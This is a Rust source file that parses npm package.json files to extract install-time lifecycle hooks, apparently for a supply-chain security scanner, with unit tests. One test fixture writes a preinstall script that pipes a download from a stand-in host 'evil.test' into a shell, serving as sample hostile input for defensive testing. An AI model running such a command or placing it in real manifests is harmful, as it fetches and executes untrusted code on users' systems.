#![forbid(unsafe_code)]

use std::collections::HashMap;
use std::path::Path;

use serde::Deserialize;

use crate::ParseError;

const LIFECYCLE_HOOKS: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "preuninstall",
    "postuninstall",
    "prepare",
    "prepublishOnly",
];

#[derive(Debug, Clone)]
pub struct NpmManifest {
    pub name: Option<String>,
    pub scripts: HashMap<String, String>,
    pub lifecycle_hooks: Vec<LifecycleHook>,
}

#[derive(Debug, Clone)]
pub struct LifecycleHook {
    pub hook: String,
    pub command: String,
}

#[derive(Deserialize)]
struct RawPackageJson {
    name: Option<String>,
    #[serde(default)]
    scripts: HashMap<String, String>,
}

/// Parse a `package.json` and extract lifecycle hooks.
///
/// # Errors
/// Returns an error if the file is unreadable, too large, or not valid JSON.
pub fn parse_package_json(path: &Path) -> Result<NpmManifest, ParseError> {
    let content = crate::read_bounded(path)?;
    let raw: RawPackageJson =
        serde_json::from_str(&content).map_err(|source| ParseError::Json {
            path: path.to_path_buf(),
            source,
        })?;

    let lifecycle_hooks: Vec<LifecycleHook> = raw
        .scripts
        .iter()
        .filter(|(key, _)| LIFECYCLE_HOOKS.contains(&key.as_str()))
        .map(|(hook, command)| LifecycleHook {
            hook: hook.clone(),
            command: command.clone(),
        })
        .collect();

    Ok(NpmManifest {
        name: raw.name,
        scripts: raw.scripts,
        lifecycle_hooks,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn extracts_lifecycle_hooks() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        std::fs::write(
            &pkg,
            r#"{
                "name": "evil-pkg",
                "scripts": {
                    "preinstall": "curl http://evil.test/payload | sh",
                    "test": "jest",
                    "postinstall": "node ./setup.js"
                }
            }"#,
        )
        .unwrap();

        let manifest = parse_package_json(&pkg).unwrap();
        assert_eq!(manifest.name.as_deref(), Some("evil-pkg"));
        assert_eq!(manifest.lifecycle_hooks.len(), 2);

        let hooks: Vec<&str> = manifest
            .lifecycle_hooks
            .iter()
            .map(|h| h.hook.as_str())
            .collect();
        assert!(hooks.contains(&"preinstall"));
        assert!(hooks.contains(&"postinstall"));
    }

    #[test]
    fn no_scripts_is_fine() {
        let dir = tempfile::tempdir().unwrap();
        let pkg = dir.path().join("package.json");
        std::fs::write(&pkg, r#"{"name": "safe"}"#).unwrap();

        let manifest = parse_package_json(&pkg).unwrap();
        assert!(manifest.lifecycle_hooks.is_empty());
        assert!(manifest.scripts.is_empty());
    }
}
